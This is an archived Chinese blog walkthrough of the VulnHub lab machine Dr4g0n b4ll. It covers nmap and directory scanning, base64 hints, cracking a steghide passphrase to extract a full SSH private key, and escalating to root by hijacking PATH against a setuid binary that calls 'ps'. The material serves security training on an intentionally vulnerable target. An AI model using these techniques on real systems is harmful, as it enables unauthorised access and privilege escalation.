---
title: Dr4g0nII
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/05/dr4g0nii
published_at: '2026-08-05'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: Dr4g0nII 下载地址： https://www.vulnhub.com/e…
license: 版权归原作者所有
content_hash: sha256:ca7aa2e101b0b4772dd3cdc84a0059aa429722308720db7e048e8bd277cffae0
---

> **原文标题**：Dr4g0nII
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/05/dr4g0nii>
> **发布日期**：2026-08-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月5日2026年8月5日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Dr4g0nII

下载地址：

https://www.vulnhub.com/entry/dr4g0n-b4ll-1,646/

## 开始

查看自己的网段：

```bash
ip a
```

我的靶机是192.168.163.131

端口扫描：

```bash
sudo nmap --min-rate 10000 192.168.163.131

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sC -sV -O -p22,80,90 192.168.163.131
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-05 15:21 +0800
Nmap scan report for 192.168.163.131
Host is up (0.0020s latency).

PORT   STATE  SERVICE VERSION
22/tcp open   ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 b5:77:4c:88:d7:27:54:1c:56:1d:48:d9:a4:1e:28:91 (RSA)
|   256 c6:a8:c8:9e:ed:0d:67:1f:ae:ad:6b:d5:dd:f1:57:a1 (ECDSA)
|_  256 fa:a9:b0:e3:06:2b:92:63:ba:11:2f:94:d6:31:90:b2 (ED25519)
80/tcp open   http    Apache httpd 2.4.38 ((Debian))
|_http-title: DRAGON BALL | Aj's
|_http-server-header: Apache/2.4.38 (Debian)
90/tcp closed dnsix
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.92 seconds
```

Linux 4.15 – 5.19，80和22端口。

漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p22,80 192.168.163.131
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --script=vuln 192.168.163.131
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-05 15:46 +0800
Nmap scan report for 192.168.163.131
Host is up (0.0067s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-enum:
|_  /robots.txt: Robots file
|_http-csrf: Couldn't find any CSRF vulnerabilities.

Nmap done: 1 IP address (1 host up) scanned in 31.80 seconds
```

有个robots.txt:

```bash
┌──(qingshu㉿localhost)-[~]
└─$ curl 192.168.163.131/robots.txt
eW91IGZpbmQgdGhlIGhpZGRlbiBkaXI=
```

尝试解密：

![image-20260805155100943](./images/02.webp)

可能暗示目录扫描，有隐藏目录

UDP扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 192.168.163.131
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-05 15:46 +0800
Nmap scan report for 192.168.163.131
Host is up (0.0019s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 96.08 seconds
```

时间同步服务。

查看80端口的服务：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ curl 192.168.163.131

<!doctype html>

<html>

<head>
<title>DRAGON BALL | Aj's</title>
</head>

<body>
        <h1 style="text-align: center;">DRAGON BALL</h1>
<img src="https://wallpapercave.com/wp/wp5385322.jpg" alt="dragon ball" width="1350" height="720">

<h2 style="text-align: center;"> hi this Aj's i'm creating this ctf</h2>

<h3 style="text-align: center;"> this my first vulnhub</h3>

<p>
        <h3><u>Dragon Ball: A History</u></h3>
        </br>When Akira Toriyama created Dragon Ball, the mangaka had no idea how iconic the franchise would become. Today, the series stands as one of the most popular and well-known anime series of all time. With over 500 chapters and even more episodes to its name, Dragon Ball has become the poster child of action-packed shonen goodness.

        </br>However, there are some anime enthusiasts who shy away from the franchise. The long-running series can be intimidating for people who don’t know the first thing about Dragon Ball, but don’t worry; ComicBook.com is here to help.

        </br>We’ve gone ahead and broken down Dragon Ball into its elements, separating the franchise’s manga from its anime series and feature films. So, if you’ve been curious about Dragon Ball and its record-breaking run, then we’ve got the answers for you.
<h3><u>Dragon Ball</u></h3>
<img src="https://media.comicbook.com/2016/10/dragon-ball-207988.jpg" width="500" height="500">
</br>When Dragon Ball hit shelves, readers ate up the series and critics praised its complex stories. As such, Toei Animation quickly secured animation rights to the series and premiered its anime adaptation in February 1986.

</br>Dragon Ball covers the first 159 chapters of the manga in about 153 episodes. The series ran for more than three years, and it only ended to divide Akira’s story into two distinct eras. The original series followed protagonist Son Goku as a child in search of seven wish-granting items known as Dragon Balls. Trained in martial arts, Goku begins traveling world to acquire the mystical objects and fights with lots of baddies along the way.

<h3><u>Dragon Ball Z</u></h3>
<img src="https://media.comicbook.com/2016/10/dragon-ball-z-207987.jpg">

</br>Shortly after Dragon Ball ended, Toei Animation began work on its sequel Dragon Ball Z. The second series debut the same month that predecessor ended and introduced fans to a
more serious, action-packed story than they had seen before.
Dragon Ball Z follows an older Goku as he and his comrades known as Z Fighters defend the planet against nefarious, overpowered villains who seek to destroy it. The series also introduces a second generation of characters to fans. For instance, Goku now has kids of his own named Gohan and Goten who he trains.

</br>br>When it comes to popularity, Dragon Ball Z reigns supreme in the fandom. This show is the one which grabbed the attention of foreign audiences and led ushered in a new era of anime lovers.
</p>
</body>
<footer>
        <h2 style="text-align: center;">THANK YOU FOR READING</h2>
        </footer>
</html>

<! VWtaS1FsSXdPVTlKUlVwQ1ZFVjNQUT09 >
```

VWtaS1FsSXdPVTlKUlVwQ1ZFVjNQUT09是三次编码的base64:

```bash
DRAGON BALL
```

龙珠。

进行目录扫描：

```bash
sudo gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://192.168.163.131 -t 64
```

-w选择字典，-u链接，-t线程

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://192.168.163.131 -t 64
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.163.131
[+] Method:                  GET
[+] Threads:                 64
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
server-status        (Status: 403) [Size: 280]
Progress: 220557 / 220557 (100.00%)
===============================================================
Finished
===============================================================
```

没有结果。

robots.txt：you find hidden dir

80端口网页： DRAGON BALL

尝试/DRAGON BALL路径 ，因为目录扫描失败，仅有的信息就这些：

![image-20260805161508100](./images/03.webp)

secret.txt:

```bash
/facebook.com
/youtube.com
/google.com
/vanakkam nanba
/customer
/customers
/taxonomy
/username
/passwd
/yesterday
/yshop
/zboard
/zeus
/aj.html
/zoom.html
/zero.html
/welcome.html
```

Vulnhub里面有jpg和Login.html

```html
┌──(qingshu㉿localhost)-[~]
└─$ curl http://192.168.163.131/DRAGON%20BALL/Vulnhub/login.html
<!DOCTYPE html>
<html>
<head>
        <title>Login Form</title>
    <style>

         body{

             margin:0;
             padding:0;

          }
          .container{
               top:50%;
               left:50%;
               position: absolute;

               transform:translate(-50%,-50%);

          }
          .card{

              padding:60px 40px 50px 40px;
              background:rgb(50,50,50);
              border-radius:10px;

          }
           #name{
               width:200px;
               border:none;
               background:transparent;
               border-bottom:3px solid white;
               padding:6px;
               margin-bottom:10px;
               color:white;

           }

           #button{
                       border-radius:20px;
                       padding:10px 20px;
                       background: dodgerblue;
                       color: white;
                       margin-top:10px;
                       border:none;
                       outline:none;

           }
            a{
                font-size:13px;
            }

    </style>

</head>

<body>
     <h1 style="text-align: center;">WELCOME TO xmen</h1>

    <img src="https://www.exploregeorgia.org/sites/default/files/styles/slideshow_large/public/2020-03/minnehaha-falls-no-logo.jpg?itok=LuPx19aG"  alt="dragon ball" width="1350" height="720">
     <div class="container">

        <div class="card">
                <input type="text" placeholder="Username" id="name"><br>
            <input type="text" placeholder="Password" id="name"><br>

            <a href="#">Forget Password?</a><br>
            <input type="submit" value="submit" id="button">

     </div>

</body>

<footer>
         <a href="aj.jpg.">Download</a>

         </footer>
</html>
```

再次尝试目录爆破：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ ffuf -w content.txt -u http://192.168.163.131/FUZZ

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://192.168.163.131/FUZZ
 :: Wordlist         : FUZZ: /home/qingshu/content.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

:: Progress: [17/17] :: Job [1/1] :: 5 req/sec :: Duration: [0:00:02] :: Errors: 0 ::

┌──(qingshu㉿localhost)-[~]
└─$
```

login.html里没有有效信息。

查看jpg：

*[图片缺失: aj]*

看看是否有隐写：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ exiftool aj.jpg
ExifTool Version Number         : 13.55
File Name                       : aj.jpg
Directory                       : .
File Size                       : 75 kB
File Modification Date/Time     : 2021:01:05 19:09:29+08:00
File Access Date/Time           : 2026:08:05 16:26:18+08:00
File Inode Change Date/Time     : 2026:08:05 16:25:38+08:00
File Permissions                : -rw-r--r--
File Type                       : JPEG
File Type Extension             : jpg
MIME Type                       : image/jpeg
JFIF Version                    : 1.01
Resolution Unit                 : None
X Resolution                    : 1
Y Resolution                    : 1
Image Width                     : 959
Image Height                    : 535
Encoding Process                : Baseline DCT, Huffman coding
Bits Per Sample                 : 8
Color Components                : 3
Y Cb Cr Sub Sampling            : YCbCr4:2:0 (2 2)
Image Size                      : 959x535
Megapixels                      : 0.513

┌──(qingshu㉿localhost)-[~]
└─$ binwalk aj.jpg

DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01
```

```bash
┌──(qingshu㉿localhost)-[~]
└─$ steghide info aj.jpg
"aj.jpg":
  format: jpeg
  capacity: 4.2 KB
Try to get information about embedded data ? (y/n) y
Enter passphrase:
steghide: could not extract any data with that passphrase!

┌──(qingshu㉿localhost)-[~]
└─$
```

尝试爆破一下：

```bash
stegseek aj.jpg /usr/share/wordlists/rockyou.txt

┌──(qingshu㉿localhost)-[~]
└─$ stegseek  aj.jpg /usr/share/wordlists/rockyou.txt
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "love"

[i] Original filename: "id_rsa".
[i] Extracting to "aj.jpg.out".
```

密码love,已经提取：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ cat aj.jpg.out
-----BEGIN OPENSSH PRIVATE KEY-----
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
Bd8180GtBAAaGtiwAAAAlrYWxpQGthbGk=
-----END OPENSSH PRIVATE KEY-----
```

是一段ssh私钥：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ mv aj.jpg.out sshkey.txt

┌──(qingshu㉿localhost)-[~]
└─$ ls
aj.jpg  fastcreak.txt  reports  reshell.php  sshkey.txt

┌──(qingshu㉿localhost)-[~]
└─$ chmod 600 sshkey.txt

┌──(qingshu㉿localhost)-[~]
└─$
```

尝试连接，但是用户名不知道。

![image-20260805203349178](./images/04.webp)

xmen,ragon ball

尝试：

![image-20260805203540082](./images/05.webp)

```bash
xmen@debian:~$ whoami
xmen
xmen@debian:~$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: ens33: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 00:0c:29:fe:7e:c3 brd ff:ff:ff:ff:ff:ff
    inet 192.168.163.131/24 brd 192.168.163.255 scope global dynamic ens33
       valid_lft 1505sec preferred_lft 1505sec
    inet6 fe80::20c:29ff:fefe:7ec3/64 scope link
       valid_lft forever preferred_lft forever
xmen@debian:~$ hostname
debian
xmen@debian:~$ uname -a
Linux debian 4.19.0-13-amd64 #1 SMP Debian 4.19.160-2 (2020-11-28) x86_64 GNU/Linux
xmen@debian:~$
```

确认无误：

```bash
xmen@debian:~$ pwd
/home/xmen
xmen@debian:~$ ls -la
total 36
drwxr-xr-x 4 xmen xmen 4096 Jan  5  2021 .
drwxr-xr-x 3 root root 4096 Jan  4  2021 ..
-rw------- 1 xmen xmen  543 Jan  5  2021 .bash_history
-rw-r--r-- 1 xmen xmen  220 Jan  3  2021 .bash_logout
-rw-r--r-- 1 xmen xmen 3526 Jan  3  2021 .bashrc
-rw-r--r-- 1 xmen xmen   43 Jan  2  2021 local.txt
-rw-r--r-- 1 xmen xmen  807 Jan  3  2021 .profile
drwxr-xr-x 2 root root 4096 Jan  4  2021 script
drwx------ 2 xmen xmen 4096 Jan  4  2021 .ssh
xmen@debian:~$ cat local.txt
your falg :192fb6275698b5ad9868c7afb62fd555xmen@debian:~$
```

查看权限,需要输入密码，发现有可以读的root权限文件script：

```bash
total 36
drwxr-xr-x 4 xmen xmen 4096 Jan  5  2021 .
drwxr-xr-x 3 root root 4096 Jan  4  2021 ..
-rw------- 1 xmen xmen  543 Jan  5  2021 .bash_history
-rw-r--r-- 1 xmen xmen  220 Jan  3  2021 .bash_logout
-rw-r--r-- 1 xmen xmen 3526 Jan  3  2021 .bashrc
-rw-r--r-- 1 xmen xmen   43 Jan  2  2021 local.txt
-rw-r--r-- 1 xmen xmen  807 Jan  3  2021 .profile
drwxr-xr-x 2 root root 4096 Jan  4  2021 script
drwx------ 2 xmen xmen 4096 Jan  4  2021 .ssh
xmen@debian:~$ file scrpit
scrpit: cannot open `scrpit' (No such file or directory)
xmen@debian:~$ file script
script: directory
xmen@debian:~$ cd script
xmen@debian:~/script$ ls
demo.c  shell
xmen@debian:~/script$ ls -la
total 32
drwxr-xr-x 2 root root  4096 Jan  4  2021 .
drwxr-xr-x 4 xmen xmen  4096 Jan  5  2021 ..
-rw-r--r-- 1 root root    75 Jan  4  2021 demo.c
-rwsr-xr-x 1 root root 16712 Jan  4  2021 shell
xmen@debian:~/script$ file shell
shell: setuid ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=5cbf04ce1e3445cc479b18bd07fdd8ce4b25e902, not stripped
xmen@debian:~/script$ file demo.c
demo.c: C source, ASCII text
xmen@debian:~/script$
```

这里面有一个名称为shell的EIF文件和demo.c:

```bash
xmen@debian:~/script$ cat demo.c
#include<unistd.h>
void main()
{ setuid(0);
  setgid(0);
  system("ps");
}
```

相当可观的提权文件，shell大概率就是demo.c编译之后的EIF文件，把shell移动到/var/www/html目录下，下载，逆向验证一下：

```bash
cp: cannot create regular file '/var/www/html/shell': Permission denied
xmen@debian:/var/www/html$ ls -la
total 104
drwxr-xr-x 3 root root  4096 Jan  5  2021  .
drwxr-xr-x 3 root root  4096 Jan  3  2021  ..
-rw-r--r-- 1 root root 75168 Jan  5  2021  aj.jpg
drwxr-xr-x 3 root root  4096 Jan  5  2021 'DRAGON BALL'
-rw-r--r-- 1 root root  4355 Jan  5  2021  index.html
-rw-r--r-- 1 root root    33 Jan  5  2021  robots.txt
-rw-r--r-- 1 root root  1899 Jan  5  2021  Vulnhub
xmen@debian:/var/www/html$
```

没有权限，暂时放弃，直接尝试PATH截取指定ps文件：

```bash
echo '#!/bin/bash' > ps
echo 'bash' >> ps
chmod +x ps
export PATH=/home/xmen:$PATH
cd script
./shell

xmen@debian:~$ cat ps
#!/bin/bash
bash
xmen@debian:~$ export PATH=/home/xmen:$PATH
xmen@debian:~$ ./script/shell
root@debian:~# whoami
root
root@debian:~#
```

成功拿到shell

```bash
root@debian:~# cd /root
root@debian:/root# ls -la
total 32
drwx------  4 root root 4096 Jan  5  2021 .
drwxr-xr-x 18 root root 4096 Jan  3  2021 ..
-rw-------  1 root root 2295 Jan  5  2021 .bash_history
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  3 root root 4096 Jan  3  2021 .local
-rw-------  1 root root    0 Jan  3  2021 .mysql_history
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root  509 Jan  5  2021 proof.txt
drwx------  2 root root 4096 Jan  4  2021 .ssh
root@debian:/root# cat proof.txt
   _____ __________
  /     \\______   \          ___  ___ _____   ____   ____
 /  \ /  \|       _/          \  \/  //     \_/ __ \ /    \
/    Y    \    |   \           >    <|  Y Y  \  ___/|   |  \
\____|__  /____|_  /__________/__/\_ \__|_|  /\___  >___|  /
        \/       \/_____/_____/     \/     \/     \/     \/

join channel:   https://t.me/joinchat/St01KnXzcGeWMKSC

your flag: 031f7d2d89b9dd2da3396a0d7b7fb3e2

root@debian:/root#
```

最后：

考察web渗透，信息收集，图片隐写，劫持PATH。

[Dr4g0nII](https://grrchmy.cn/2026/08/05/dr4g0nii/)
<https://grrchmy.cn/2026/08/05/dr4g0nii/>

作者
:   清屿

发布于
:   2026年8月5日

更新于
:   2026年8月5日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
